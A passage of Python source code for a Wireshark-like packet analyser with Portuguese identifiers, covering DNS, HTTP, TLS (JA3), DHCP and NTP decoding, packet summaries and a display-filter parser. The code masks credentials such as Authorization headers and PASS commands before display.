        except (struct.error, IndexError, ValueError, UnicodeError) as e:
            p["erros"].append(f"Falha ao decodificar L7: {e}")
            res = None
        if res is None:
            svc = servico(dp) or servico(sp)
            campos = {"tamanho": len(d), "servico_por_porta": svc or "desconhecido",
                      "ascii": ascii_legivel(d, 120), "entropia_bits_byte": round(entropia(d[:512]), 2)}
            p["camadas"]["l7"] = camada("Dados", off, len(d), campos)
            p["protos"].append("dados")
            return
        nome, campos, info = res
        p["camadas"]["l7"] = camada(nome, off, len(d), campos)
        chave = {"mDNS": "mdns", "LLMNR": "llmnr", "NetBIOS-NS": "netbios", "POP3": "pop"}.get(nome, nome.lower())
        p["protos"].append(chave)
        if chave == "mdns" or chave == "llmnr":
            p["protos"].append("dns")
        if nome.startswith("TLS") or nome.startswith("SSL"):
            p["protos"].append("tls")
        p["protocolo"] = nome
        p["_info"] = info

    def _dns_nome(self, d, pos):
        rotulos, saltos, fim = [], 0, None
        while True:
            ln = d[pos]
            if ln == 0:
                pos += 1
                break
            if ln & 0xC0 == 0xC0:
                ptr = ((ln & 0x3F) << 8) | d[pos + 1]
                if fim is None:
                    fim = pos + 2
                pos = ptr
                saltos += 1
                if saltos > 30:
                    raise ValueError("loop de compressão DNS")
                continue
            rotulos.append(d[pos + 1:pos + 1 + ln].decode("utf-8", "replace"))
            pos += 1 + ln
        return ".".join(rotulos) or "<raiz>", (fim if fim is not None else pos)

    def _dns(self, d, nome_proto="DNS"):
        ident, flags, qd, an, ns, ar = struct.unpack("!HHHHHH", d[:12])
        qr = flags >> 15
        opcode = (flags >> 11) & 0xF
        rcode = flags & 0xF
        bandeiras = [n for n, b in (("QR", 15), ("AA", 10), ("TC", 9), ("RD", 8), ("RA", 7), ("AD", 5), ("CD", 4)) if flags >> b & 1]
        pos = 12
        consultas, respostas = [], []
        for _ in range(min(qd, 20)):
            nome, pos = self._dns_nome(d, pos)
            t, c = struct.unpack("!HH", d[pos:pos + 4]); pos += 4
            consultas.append({"nome": nome, "tipo": DNS_TIPOS.get(t, str(t)), "classe": "IN" if (c & 0x7FFF) == 1 else str(c)})
        for secao, qtd in (("resposta", an), ("autoridade", ns), ("adicional", ar)):
            for _ in range(min(qtd, 40)):
                if pos >= len(d):
                    break
                nome, pos = self._dns_nome(d, pos)
                t, c, ttl, rdl = struct.unpack("!HHIH", d[pos:pos + 10]); pos += 10
                rd = d[pos:pos + rdl]
                valor = self._dns_rdata(d, pos, t, rd)
                pos += rdl
                if t == 41:
                    continue  # EDNS OPT
                respostas.append({"secao": secao, "nome": nome, "tipo": DNS_TIPOS.get(t, str(t)), "ttl": ttl, "dado": valor})
        campos = {
            "id_transacao": f"0x{ident:04x}", "tipo_mensagem": "Resposta" if qr else "Consulta",
            "opcode": {0: "QUERY (padrão)", 1: "IQUERY", 2: "STATUS", 4: "NOTIFY", 5: "UPDATE"}.get(opcode, str(opcode)),
            "flags": " ".join(bandeiras) or "nenhuma", "flags_hex": f"0x{flags:04x}",
            "rcode": DNS_RCODES.get(rcode, str(rcode)),
            "qtd_consultas": qd, "qtd_respostas": an, "qtd_autoridade": ns, "qtd_adicional": ar,
            "consultas": consultas, "respostas": respostas,
        }
        q = consultas[0] if consultas else {"nome": "?", "tipo": "?"}
        if qr:
            ans = [r["dado"] for r in respostas if r["secao"] == "resposta"][:4]
            info = f"Resposta 0x{ident:04x} {q['tipo']} {q['nome']}"
            info += f" → {', '.join(map(str, ans))}" if ans else f" [{campos['rcode']}]"
        else:
            info = f"Consulta padrão 0x{ident:04x} {q['tipo']} {q['nome']}"
        return nome_proto, campos, info

    def _dns_rdata(self, d, pos, t, rd):
        if t == 1 and len(rd) == 4:
            return socket.inet_ntoa(rd)
        if t == 28 and len(rd) == 16:
            return socket.inet_ntop(socket.AF_INET6, rd)
        if t in (2, 5, 12):
            return self._dns_nome(d, pos)[0]
        if t == 15:
            return f"{struct.unpack('!H', rd[:2])[0]} {self._dns_nome(d, pos + 2)[0]}"
        if t == 16:
            out, i = [], 0
            while i < len(rd):
                ln = rd[i]; out.append(rd[i + 1:i + 1 + ln].decode("utf-8", "replace")); i += 1 + ln
            return " ".join(f'"{x}"' for x in out)
        if t == 33 and len(rd) >= 6:
            pr, w, port = struct.unpack("!HHH", rd[:6])
            return f"{pr} {w} {port} {self._dns_nome(d, pos + 6)[0]}"
        if t == 6:
            m, p2 = self._dns_nome(d, pos)
            r, p3 = self._dns_nome(d, p2)
            serial = struct.unpack("!I", d[p3:p3 + 4])[0]
            return f"{m} {r} serial={serial}"
        return rd.hex()

    def _http(self, d, nome="HTTP"):
        cab_fim = d.find(b"\r\n\r\n")
        cab = d[:cab_fim] if cab_fim >= 0 else d
        corpo = d[cab_fim + 4:] if cab_fim >= 0 else b""
        linhas = cab.decode("latin-1").split("\r\n")
        primeira = linhas[0]
        headers = {}
        for ln in linhas[1:60]:
            if ":" in ln:
                k, v = ln.split(":", 1)
                headers[k.strip()] = v.strip()[:400]
        campos = {"linha_inicial": primeira[:500], "cabecalhos": headers,
                  "tam_corpo_no_pacote": len(corpo), "cabecalho_completo": cab_fim >= 0}
        hl = {k.lower(): v for k, v in headers.items()}
        if primeira.startswith("HTTP/"):
            partes = primeira.split(" ", 2)
            campos.update({"tipo": "Resposta", "versao": partes[0],
                           "status": int(partes[1]) if len(partes) > 1 and partes[1].isdigit() else None,
                           "motivo": partes[2] if len(partes) > 2 else ""})
            info = primeira
        else:
            partes = primeira.split(" ")
            campos.update({"tipo": "Requisição", "metodo": partes[0],
                           "uri": partes[1] if len(partes) > 1 else "",
                           "versao": partes[2] if len(partes) > 2 else ""})
            info = primeira
            if hl.get("host"):
                info += f"  (Host: {hl['host']})"
        for k_orig, k_novo in (("host", "host"), ("user-agent", "user_agent"), ("content-type", "content_type"),
                               ("content-length", "content_length"), ("server", "servidor"),
                               ("cookie", "cookie"), ("set-cookie", "set_cookie"), ("location", "location"),
                               ("authorization", "authorization"), ("referer", "referer")):
            if k_orig in hl:
                campos[k_novo] = hl[k_orig]
        if corpo:
            campos["corpo_preview"] = ascii_legivel(corpo, 300)
        if "authorization" in campos:  # nunca expõe credencial completa na interface
            campos["authorization"] = campos["authorization"].split(" ")[0] + " <oculto>"
            campos["cabecalhos"] = {k: ("<oculto>" if k.lower() == "authorization" else v) for k, v in headers.items()}
        return nome, campos, info

    def _tls(self, d):
        registros, i = [], 0
        campos = {"registros": registros}
        info_partes, nome = [], "TLS"
        while i + 5 <= len(d) and len(registros) < 12:
            ctype, ver, ln = struct.unpack("!BHH", d[i:i + 5])
            if ctype not in TLS_CONTEUDO or (ver >> 8) != 3:
                break
            corpo = d[i + 5:i + 5 + ln]
            reg = {"tipo": TLS_CONTEUDO[ctype], "versao_registro": TLS_VERSOES.get(ver, hex(ver)), "tamanho": ln}
            if ctype == 22 and len(corpo) >= 4:
                hs = corpo[0]
                reg["handshake"] = TLS_HANDSHAKE.get(hs, f"tipo {hs} (provavelmente criptografado)")
                if hs == 1:
                    reg.update(self._client_hello(corpo[4:]))
                    campos.update({k: reg[k] for k in ("sni", "alpn", "versoes_suportadas", "ja3", "ja3_hash",
                                                      "qtd_cifras", "versao_max") if k in reg})
                    info_partes.append(f"Client Hello" + (f" (SNI={reg['sni']})" if reg.get("sni") else ""))
                elif hs == 2:
                    reg.update(self._server_hello(corpo[4:]))
                    campos.update({k: reg[k] for k in ("versao_negociada", "cifra_escolhida", "ja3s", "ja3s_hash") if k in reg})
                    info_partes.append(f"Server Hello ({reg.get('versao_negociada', '?')}, {reg.get('cifra_escolhida', '?')})")
                else:
                    info_partes.append(reg["handshake"])
            elif ctype == 21 and len(corpo) >= 2:
                reg["nivel"] = {1: "warning", 2: "fatal"}.get(corpo[0], "criptografado")
                reg["descricao"] = corpo[1]
                info_partes.append(f"Alert ({reg['nivel']})")
            elif ctype == 23:
                info_partes.append(f"Application Data ({ln} bytes criptografados)")
            else:
                info_partes.append(TLS_CONTEUDO[ctype])
            registros.append(reg)
            i += 5 + ln
        # Versão só é confiável no Hello (o registro de camada usa 0x0301/0x0303 por compatibilidade)
        v = campos.get("versao_negociada") or campos.get("versao_max")
        nome = v.replace("TLS ", "TLSv").replace("SSL ", "SSLv") if v else "TLS"
        return nome, campos, ", ".join(info_partes) or "Registro TLS"

    def _client_hello(self, h):
        r = {}
        ver = struct.unpack("!H", h[:2])[0]
        r["versao_hello"] = TLS_VERSOES.get(ver, hex(ver))
        o = 2 + 32
        sid_len = h[o]; o += 1 + sid_len
        cs_len = struct.unpack("!H", h[o:o + 2])[0]; o += 2
        cifras = [struct.unpack("!H", h[o + k:o + k + 2])[0] for k in range(0, cs_len, 2)]
        o += cs_len
        comp_len = h[o]; o += 1 + comp_len
        exts, grupos, formatos, versoes, alpn, sni = [], [], [], [], [], None
        if o + 2 <= len(h):
            ext_total = struct.unpack("!H", h[o:o + 2])[0]; o += 2
            fim = min(len(h), o + ext_total)
            while o + 4 <= fim:
                et, el = struct.unpack("!HH", h[o:o + 4])
                ev = h[o + 4:o + 4 + el]
                exts.append(et)
                if et == 0 and len(ev) > 5:
                    sni = ev[5:5 + struct.unpack("!H", ev[3:5])[0]].decode("ascii", "replace") if ev[2] == 0 else None
                elif et == 10 and len(ev) >= 2:
                    grupos = [struct.unpack("!H", ev[2 + k:4 + k])[0] for k in range(0, struct.unpack("!H", ev[:2])[0], 2)]
                elif et == 11 and ev:
                    formatos = list(ev[1:1 + ev[0]])
                elif et == 16 and len(ev) > 2:
                    k = 2
                    while k < len(ev):
                        ln = ev[k]; alpn.append(ev[k + 1:k + 1 + ln].decode("latin-1")); k += 1 + ln
                elif et == 43 and ev:
                    versoes = [struct.unpack("!H", ev[1 + k:3 + k])[0] for k in range(0, ev[0], 2)]
                o += 4 + el
        sem_grease = lambda xs: [x for x in xs if not eh_grease(x)]
        ja3 = ",".join([str(ver), "-".join(map(str, sem_grease(cifras))), "-".join(map(str, sem_grease(exts))),
                        "-".join(map(str, sem_grease(grupos))), "-".join(map(str, formatos))])
        vs = [v for v in sem_grease(versoes)] or [ver]
        r.update({
            "sni": sni, "alpn": alpn, "qtd_cifras": len(cifras),
            "cifras": [TLS_CIFRAS.get(c, f"0x{c:04x}") for c in cifras[:30]],
            "extensoes": [TLS_EXTENSOES.get(e, str(e)) for e in exts],
            "versoes_suportadas": [TLS_VERSOES.get(v, hex(v)) for v in vs],
            "versao_max": TLS_VERSOES.get(max(vs), hex(max(vs))),
            "ja3": ja3, "ja3_hash": hashlib.md5(ja3.encode(), usedforsecurity=False).hexdigest(),
        })
        return r

    def _server_hello(self, h):
        ver = struct.unpack("!H", h[:2])[0]
        o = 2 + 32
        o += 1 + h[o]
        cifra = struct.unpack("!H", h[o:o + 2])[0]; o += 3
        exts, negociada = [], ver
        if o + 2 <= len(h):
            fim = min(len(h), o + 2 + struct.unpack("!H", h[o:o + 2])[0]); o += 2
            while o + 4 <= fim:
                et, el = struct.unpack("!HH", h[o:o + 4])
                exts.append(et)
                if et == 43 and el == 2:
                    negociada = struct.unpack("!H", h[o + 4:o + 6])[0]
                o += 4 + el
        ja3s = f"{ver},{cifra},{'-'.join(map(str, exts))}"
        return {"versao_negociada": TLS_VERSOES.get(negociada, hex(negociada)),
                "cifra_escolhida": TLS_CIFRAS.get(cifra, f"0x{cifra:04x}"),
                "ja3s": ja3s, "ja3s_hash": hashlib.md5(ja3s.encode(), usedforsecurity=False).hexdigest()}

    def _dhcp(self, d):
        op, htype, hlen, hops, xid, secs, flags = struct.unpack("!BBBBIHH", d[:12])
        ci, yi, si, gi = (socket.inet_ntoa(d[k:k + 4]) for k in (12, 16, 20, 24))
        chaddr = mac_str(d[28:28 + min(hlen, 16)])
        campos = {"op": "BOOTREQUEST" if op == 1 else "BOOTREPLY", "xid": f"0x{xid:08x}",
                  "mac_cliente": chaddr, "ip_cliente": ci, "ip_oferecido": yi,
                  "ip_servidor": si, "ip_relay": gi, "broadcast": bool(flags & 0x8000)}
        tipo = None
        if d[236:240] == b"\x63\x82\x53\x63":
            o = 240
            while o < len(d) and d[o] != 255:
                if d[o] == 0:
                    o += 1; continue
                k, ln = d[o], d[o + 1]
                v = d[o + 2:o + 2 + ln]
                if k == 53:
                    tipo = DHCP_TIPOS.get(v[0], str(v[0])); campos["tipo_mensagem"] = tipo
                elif k == 50:
                    campos["ip_solicitado"] = socket.inet_ntoa(v)
                elif k == 12:
                    campos["hostname"] = v.decode("latin-1")
                elif k == 54:
                    campos["servidor_dhcp"] = socket.inet_ntoa(v)
                elif k == 51:
                    campos["tempo_concessao_s"] = struct.unpack("!I", v)[0]
                elif k == 1:
                    campos["mascara"] = socket.inet_ntoa(v)
                elif k == 3:
                    campos["roteador"] = socket.inet_ntoa(v[:4])
                elif k == 6:
                    campos["dns"] = [socket.inet_ntoa(v[j:j + 4]) for j in range(0, len(v), 4)]
                elif k == 60:
                    campos["vendor_class"] = v.decode("latin-1")
                o += 2 + ln
        info = f"DHCP {tipo or campos['op']} xid=0x{xid:08x} cliente={chaddr}"
        if campos.get("hostname"):
            info += f" ({campos['hostname']})"
        return "DHCP", campos, info

    def _ntp(self, d):
        b0, estrato = d[0], d[1]
        modo = b0 & 7
        nomes = {1: "simétrico ativo", 2: "simétrico passivo", 3: "cliente", 4: "servidor", 5: "broadcast", 6: "controle", 7: "privado (monlist?)"}
        campos = {"leap": b0 >> 6, "versao": (b0 >> 3) & 7, "modo": nomes.get(modo, str(modo)), "estrato": estrato}
        if len(d) >= 48:
            seg = struct.unpack("!I", d[40:44])[0]
            if seg:
                campos["transmit_timestamp"] = fmt_ts(seg - 2208988800)
        return "NTP", campos, f"NTP v{campos['versao']} {campos['modo']} estrato={estrato}"

    def _texto(self, d, nome):
        if nome == "Telnet" and b"\xff" in d:
            negs = d.count(b"\xff")
            d = re.sub(rb"\xff[\xfb-\xfe].|\xff[\xf0-\xfa]", b"", d)
            extra = {"negociacoes_iac": negs}
        else:
            extra = {}
        txt = d.decode("latin-1")
        linhas = [ln for ln in re.split(r"\r?\n", txt) if ln.strip()][:8]
        campos = {"linhas": [ascii_legivel(ln.encode("latin-1"), 200) for ln in linhas], **extra}
        sensivel = re.compile(r"(?i)^(PASS\s|AUTH\s|\S+\s+LOGIN\s)")
        campos["linhas"] = [sensivel.match(ln).group(1).strip() + " <oculto>" if sensivel.match(ln) else ln for ln in campos["linhas"]]
        prim = linhas[0] if linhas else ""
        m = re.match(r"^(\d{3})[ -](.*)", prim)
        if m:
            campos.update({"tipo": "Resposta", "codigo": int(m.group(1)), "mensagem": m.group(2)[:200]})
        elif prim:
            partes = prim.split(" ", 1)
            campos.update({"tipo": "Comando", "comando": partes[0].upper()[:20]})
            arg = partes[1] if len(partes) > 1 else ""
            if sensivel.match(prim):
                arg = "<oculto>"
            campos["argumento"] = arg[:200]
        info = (campos["linhas"][0][:120] if campos["linhas"] else "") or f"{nome} ({len(d)} bytes)"
        return nome, campos, info

    # ------------------------------------------------------------------ RESUMO
    def resumir(self, p):
        c = p["camadas"]
        l2 = c.get("l2", {}).get("campos", {})
        l3 = c.get("l3", {}).get("campos", {})
        l4c = c.get("l4", {})
        l4 = l4c.get("campos", {})
        if c.get("l3", {}).get("protocolo") == "ARP":
            ip_src, ip_dst = l3.get("ip_remetente"), l3.get("ip_alvo")
        else:
            ip_src, ip_dst = l3.get("ip_origem"), l3.get("ip_destino")
        flags = ""
        if l4c.get("protocolo") == "TCP":
            flags = l4.get("flags", "")
        elif l4c.get("protocolo") in ("ICMP", "ICMPv6"):
            flags = f"tipo={l4.get('tipo')} cód={l4.get('codigo')}"
        elif c.get("l3", {}).get("protocolo") == "ARP":
            flags = "REQUEST" if l3.get("operacao") == 1 else "REPLY"
        info = p.pop("_info", None)
        if info is None:
            info = self.info_tcp_udp(p)
        payload = ""
        if p.get("payload_tamanho") and p.get("_raw_payload_preview") is not None:
            payload = p["_raw_payload_preview"]
        p["resumo"] = {
            "protocolo": p["protocolo"],
            "mac_src": l2.get("mac_origem"), "mac_dst": l2.get("mac_destino"),
            "ip_src": ip_src or l2.get("mac_origem"), "ip_dst": ip_dst or l2.get("mac_destino"),
            "porta_src": l4.get("porta_origem"), "porta_dst": l4.get("porta_destino"),
            "flags": flags, "ttl": l3.get("ttl"), "info": info, "payload": payload,
        }
        return p

    @staticmethod
    def info_tcp_udp(p):
        l4c = p["camadas"].get("l4")
        if not l4c:
            l2 = p["camadas"].get("l2", {}).get("campos", {})
            return f"{p['protocolo']} {l2.get('ethertype_nome', '')}".strip()
        f = l4c["campos"]
        if l4c["protocolo"] == "TCP":
            seq = f.get("seq_rel", f["seq"])
            ack = f.get("ack_rel", f["ack"])
            s = f"{f['porta_origem']} → {f['porta_destino']} [{f['flags']}] Seq={seq}"
            if f["ack_flag"]:
                s += f" Ack={ack}"
            s += f" Win={f['janela']} Len={f['tam_payload']}"
            if "mss" in f:
                s += f" MSS={f['mss']}"
            if "window_scale" in f:
                s += f" WS={f['window_scale']}"
            return s
        if l4c["protocolo"] == "UDP":
            return f"{f['porta_origem']} → {f['porta_destino']} Len={f['tam_payload']}"
        return l4c["protocolo"]


# =============================================================================
#  FILTRO DE EXIBIÇÃO (sintaxe estilo Wireshark + primitivas tcpdump)
# =============================================================================


class ErroFiltro(Exception):
    pass


def _campo(p, cam, nome):
    return p["camadas"].get(cam, {}).get("campos", {}).get(nome)


def _l7(p, nome):
    return _campo(p, "l7", nome)


def _lista(*vals):
    return [v for v in vals if v is not None and v != ""]


def _ips(p, qual):
    r = p["resumo"]
    l3 = p["camadas"].get("l3", {}).get("protocolo")
    if l3 not in ("IPv4", "IPv6", "ARP"):
        return []
    return _lista(r.get("ip_src")) if qual == "src" else _lista(r.get("ip_dst")) if qual == "dst" else _lista(r.get("ip_src"), r.get("ip_dst"))


def _tcp(p, campo):
    if p["camadas"].get("l4", {}).get("protocolo") != "TCP":
        return []
    return _lista(_campo(p, "l4", campo))


def _udp(p, campo):
    if p["camadas"].get("l4", {}).get("protocolo") != "UDP":
        return []
    return _lista(_campo(p, "l4", campo))


CAMPOS_FILTRO = {
    "frame.number": lambda p: [p["id"]],
    "frame.len": lambda p: [p["tamanho"]],
    "frame.time_epoch": lambda p: [p["ts"]],
    "eth.src": lambda p: _lista(_campo(p, "l2", "mac_origem")),
    "eth.dst": lambda p: _lista(_campo(p, "l2", "mac_destino")),
    "eth.addr": lambda p: _lista(_campo(p, "l2", "mac_origem"), _campo(p, "l2", "mac_destino")),
    "eth.type": lambda p: _lista(_campo(p, "l2", "ethertype")),
    "wlan.ssid": lambda p: _lista(_campo(p, "l2", "ssid")),
    "wlan.bssid": lambda p: _lista(_campo(p, "l2", "bssid")),
    "wlan.sa": lambda p: _lista(_campo(p, "l2", "mac_origem")) if "wlan" in p["protos"] else [],
    "wlan.da": lambda p: _lista(_campo(p, "l2", "mac_destino")) if "wlan" in p["protos"] else [],
    "wlan.addr": lambda p: _lista(_campo(p, "l2", "mac_origem"), _campo(p, "l2", "mac_destino"), _campo(p, "l2", "bssid")) if "wlan" in p["protos"] else [],
    "wlan.type": lambda p: _lista(_campo(p, "l2", "tipo_quadro")) if "wlan" in p["protos"] else [],
    "wlan.subtype": lambda p: _lista(_campo(p, "l2", "subtipo")) if "wlan" in p["protos"] else [],
    "wlan.signal": lambda p: _lista(_campo(p, "l2", "sinal_dbm")),
    "wlan.channel": lambda p: _lista(_campo(p, "l2", "canal")),
    "wlan.net_channel": lambda p: _lista(_campo(p, "l2", "canal_rede")),
    "wlan.security": lambda p: _lista(_campo(p, "l2", "seguranca")),
    "vlan.id": lambda p: _lista(_campo(p, "l2", "vlan_id")),
    "arp.opcode": lambda p: _lista(_campo(p, "l3", "operacao")) if "arp" in p["protos"] else [],
    "ip.src": lambda p: _ips(p, "src"), "ip.dst": lambda p: _ips(p, "dst"),
    "ip.addr": lambda p: _ips(p, "addr"), "host": lambda p: _ips(p, "addr"),
    "ipv6.src": lambda p: _ips(p, "src"), "ipv6.dst": lambda p: _ips(p, "dst"), "ipv6.addr": lambda p: _ips(p, "addr"),
    "ip.ttl": lambda p: _lista(p["resumo"].get("ttl")), "ipv6.hlim": lambda p: _lista(p["resumo"].get("ttl")),
    "ip.proto": lambda p: _lista(_campo(p, "l3", "protocolo"), _campo(p, "l3", "proximo_cabecalho")),
    "ip.version": lambda p: _lista(_campo(p, "l3", "versao")),
    "ip.len": lambda p: _lista(_campo(p, "l3", "tam_total")),
    "ip.flags.df": lambda p: [int(bool(_campo(p, "l3", "df")))] if "ip" in p["protos"] else [],
    "ip.flags.mf": lambda p: [int(bool(_campo(p, "l3", "mf")))] if "ip" in p["protos"] else [],
    "tcp.srcport": lambda p: _tcp(p, "porta_origem"), "tcp.dstport": lambda p: _tcp(p, "porta_destino"),
    "tcp.port": lambda p: _tcp(p, "porta_origem") + _tcp(p, "porta_destino"),
    "tcp.seq": lambda p: _tcp(p, "seq_rel") or _tcp(p, "seq"), "tcp.ack": lambda p: _tcp(p, "ack_rel") or _tcp(p, "ack"),
    "tcp.seq_raw": lambda p: _tcp(p, "seq"), "tcp.len": lambda p: _tcp(p, "tam_payload"),
    "tcp.window_size": lambda p: _tcp(p, "janela"), "tcp.stream": lambda p: _tcp(p, "stream"),
    "tcp.flags": lambda p: _tcp(p, "flags"),
    "tcp.flags.syn": lambda p: _tcp(p, "syn"), "tcp.flags.ack": lambda p: _tcp(p, "ack_flag"),
    "tcp.flags.fin": lambda p: _tcp(p, "fin"), "tcp.flags.reset": lambda p: _tcp(p, "rst"),
    "tcp.flags.rst": lambda p: _tcp(p, "rst"), "tcp.flags.push": lambda p: _tcp(p, "psh"),
    "tcp.flags.psh": lambda p: _tcp(p, "psh"), "tcp.flags.urg": lambda p: _tcp(p, "urg"),
    "udp.srcport": lambda p: _udp(p, "porta_origem"), "udp.dstport": lambda p: _udp(p, "porta_destino"),
    "udp.port": lambda p: _udp(p, "porta_origem") + _udp(p, "porta_destino"),
    "udp.length": lambda p: _udp(p, "comprimento"),
    "port": lambda p: _lista(p["resumo"].get("porta_src"), p["resumo"].get("porta_dst")),
    "srcport": lambda p: _lista(p["resumo"].get("porta_src")),
    "dstport": lambda p: _lista(p["resumo"].get("porta_dst")),
    "icmp.type": lambda p: _lista(_campo(p, "l4", "tipo")) if "icmp" in p["protos"] or "icmpv6" in p["protos"] else [],
    "icmp.code": lambda p: _lista(_campo(p, "l4", "codigo")) if "icmp" in p["protos"] or "icmpv6" in p["protos"] else [],
    "dns.qry.name": lambda p: [q["nome"] for q in (_l7(p, "consultas") or [])] if "dns" in p["protos"] else [],
    "dns.qry.type": lambda p: [q["tipo"] for q in (_l7(p, "consultas") or [])] if "dns" in p["protos"] else [],
    "dns.resp": lambda p: [str(r["dado"]) for r in (_l7(p, "respostas") or [])] if "dns" in p["protos"] else [],
    "dns.id": lambda p: _lista(_l7(p, "id_transacao")) if "dns" in p["protos"] else [],
    "dns.flags.response": lambda p: [int(_l7(p, "tipo_mensagem") == "Resposta")] if "dns" in p["protos"] else [],
    "dns.rcode": lambda p: _lista(_l7(p, "rcode")) if "dns" in p["protos"] else [],
    "dns.time": lambda p: _lista(_l7(p, "tempo_resposta_ms")) if "dns" in p["protos"] else [],
    "http.host": lambda p: _lista(_l7(p, "host")) if "http" in p["protos"] else [],
    "http.request.method": lambda p: _lista(_l7(p, "metodo")) if "http" in p["protos"] else [],
    "http.method": lambda p: _lista(_l7(p, "metodo")) if "http" in p["protos"] else [],
    "http.request.uri": lambda p: _lista(_l7(p, "uri")) if "http" in p["protos"] else [],
    "http.uri": lambda p: _lista(_l7(p, "uri")) if "http" in p["protos"] else [],
    "http.response.code": lambda p: _lista(_l7(p, "status")) if "http" in p["protos"] else [],
    "http.status": lambda p: _lista(_l7(p, "status")) if "http" in p["protos"] else [],
    "http.user_agent": lambda p: _lista(_l7(p, "user_agent")) if "http" in p["protos"] else [],
    "http.request": lambda p: [1] if _l7(p, "tipo") == "Requisição" and "http" in p["protos"] else [],
    "http.response": lambda p: [1] if _l7(p, "tipo") == "Resposta" and "http" in p["protos"] else [],
    "tls.sni": lambda p: _lista(_l7(p, "sni")) if "tls" in p["protos"] else [],
    "tls.handshake.extensions_server_name": lambda p: _lista(_l7(p, "sni")) if "tls" in p["protos"] else [],
    "tls.ja3": lambda p: _lista(_l7(p, "ja3_hash")) if "tls" in p["protos"] else [],
    "tls.version": lambda p: _lista(_l7(p, "versao_negociada"), _l7(p, "versao_max")) if "tls" in p["protos"] else [],
    "ssh.banner": lambda p: _lista(_l7(p, "banner")) if "ssh" in p["protos"] else [],
    "dhcp.hostname": lambda p: _lista(_l7(p, "hostname")) if "dhcp" in p["protos"] else [],
    "proto": lambda p: [p["protocolo"]], "protocolo": lambda p: [p["protocolo"]],
    "info": lambda p: _lista(p["resumo"].get("info")),
    "alerta": lambda p: [len(p["alertas"])] if p["alertas"] else [],
}
CAMPOS_IP = {"ip.src", "ip.dst", "ip.addr", "host", "ipv6.src", "ipv6.dst", "ipv6.addr"}

_TOKEN_RE = re.compile(r"""\s*(?:
    (?P<par>[()])|
    (?P<op>==|!=|>=|<=|>|<|=|~)|
    (?P<log>&&|\|\|)|
    (?P<nao>!)|
    (?P<str>"(?:[^"\\]|\\.)*"|'[^']*')|
    (?P<pal>[A-Za-z0-9_.:/\-*]+)
)""", re.X)


class FiltroExibicao:
    """
    Gramática:
        expr   := ou
        ou     := e (('or'|'||') e)*
        e      := nao (('and'|'&&') nao)*
        nao    := ('not'|'!') nao | atomo
        atomo  := '(' expr ')' | primitiva
        primitiva := [tcp|udp] [src|dst] (host|port|net) VALOR      (tcpdump)
                   | CAMPO [OP VALOR]                               (Wireshark)
        OP := == != > < >= <= contains matches(~)
    """

    def __init__(self, texto):
        self.texto = (texto or "").strip()
        self.tokens = self._tokenizar(self.texto)
        self.i = 0
        self.arvore = None
        if self.tokens:
            self.arvore = self._ou()
            if self.i < len(self.tokens):
                raise ErroFiltro(f"Token inesperado: '{self.tokens[self.i][1]}'")

    def _tokenizar(self, t):
        toks, pos = [], 0
        while pos < len(t):
            if t[pos:].strip() == "":
                break
            m = _TOKEN_RE.match(t, pos)
            if not m or m.end() == pos:
                raise ErroFiltro(f"Caractere inválido na posição {pos}: '{t[pos]}'")
            tipo = m.lastgroup
            val = m.group(tipo)
            if tipo == "pal" and val.lower() in ("and", "or", "not", "contains", "matches"):
                tipo = {"and": "log", "or": "log", "not": "nao"}.get(val.lower(), "op")
                val = {"and": "&&", "or": "||", "not": "!"}.get(val.lower(), val.lower())
            if tipo == "str":
                val = re.sub(r'\\(.)', r'\1', val[1:-1]) if val[0] == '"' else val[1:-1]
            toks.append((tipo, val))
            pos = m.end()
        return toks

    def _ver(self, tipo=None, val=None):
        if self.i >= len(self.tokens):
            return None
        t = self.tokens[self.i]
        if tipo and t[0] != tipo:
            return None
        if val and t[1] != val:
            return None
        return t

    def _comer(self):
        t = self.tokens[self.i]
        self.i += 1
        return t

    def _ou(self):
        no = self._e()
        while self._ver("log", "||"):
            self._comer()
            no = ("ou", no, self._e())
        return no

    def _e(self):
        no = self._nao()
        while self._ver("log", "&&"):
            self._comer()
            no = ("e", no, self._nao())
        return no

    def _nao(self):
        if self._ver("nao"):
            self._comer()
            return ("nao", self._nao())
        return self._atomo()

    def _valor(self):
        t = self._ver()
        if t is None or t[0] not in ("pal", "str"):
            raise ErroFiltro("Valor esperado ao final da expressão")
        self._comer()
        return t[1]

    def _atomo(self):
        t = self._ver()
        if t is None:
            raise ErroFiltro("Expressão incompleta")
        if t == ("par", "("):
            self._comer()
            no = self._ou()
            if not self._ver("par", ")"):
                raise ErroFiltro("Parêntese ')' não fechado")
            self._comer()
            return no
        if t[0] != "pal":
            raise ErroFiltro(f"Esperado campo/protocolo, encontrado '{t[1]}'")
        self._comer()
        nome = t[1].lower()
        # ---- primitivas estilo tcpdump
        proto = None
        if nome in ("tcp", "udp") and self._ver("pal") and self._ver()[1].lower() in ("port", "src", "dst"):
            proto, nome = nome, self._comer()[1].lower()
        direcao = None
        if nome in ("src", "dst"):
            direcao = nome
            prox = self._ver("pal")
            if prox and prox[1].lower() in ("host", "port", "net"):
                nome = self._comer()[1].lower()
            else:
                nome = "host"
        if nome in ("host", "port", "net") and not self._ver("op"):
            valor = self._valor()
            if nome == "port":
                campo = f"{proto + '.' if proto else ''}{(direcao + 'port') if direcao else 'port'}"
                if proto and direcao:
                    campo = f"{proto}.{direcao}port"
                elif not proto and direcao:
                    campo = f"{direcao}port"
                return ("cmp", campo, "==", valor)
            campo = f"ip.{direcao}" if direcao else "ip.addr"
            if nome == "net" and "/" not in valor:
                raise ErroFiltro("'net' exige notação CIDR, ex.: net 192.168.0.0/24")
            no = ("cmp", campo, "==", valor)
            return ("e", ("proto", proto), no) if proto else no
        if proto:
            return ("proto", proto)
        # ---- campo [op valor]
        if self._ver("op"):
            op = self._comer()[1]
            op = {"=": "==", "~": "matches"}.get(op, op)
            valor = self._valor()
            if nome not in CAMPOS_FILTRO:
                raise ErroFiltro(f"Campo desconhecido: '{nome}'")
            if op == "matches":
                try:
                    re.compile(valor, re.I)
                except re.error as e:
                    raise ErroFiltro(f"Regex inválida: {e}")
            return ("cmp", nome, op, valor)
        if nome == "ssl":
            nome = "tls"
        if nome in PROTOS_CONHECIDOS:
            return ("proto", nome)
        if nome in CAMPOS_FILTRO:
            return ("existe", nome)
        raise ErroFiltro(f"Protocolo ou campo desconhecido: '{nome}'")

    def __call__(self, p):
        return True if self.arvore is None else self._avaliar(self.arvore, p)

    def _avaliar(self, no, p):
        k = no[0]
        if k == "e":
            return self._avaliar(no[1], p) and self._avaliar(no[2], p)
        if k == "ou":
            return self._avaliar(no[1], p) or self._avaliar(no[2], p)
        if k == "nao":
            return not self._avaliar(no[1], p)
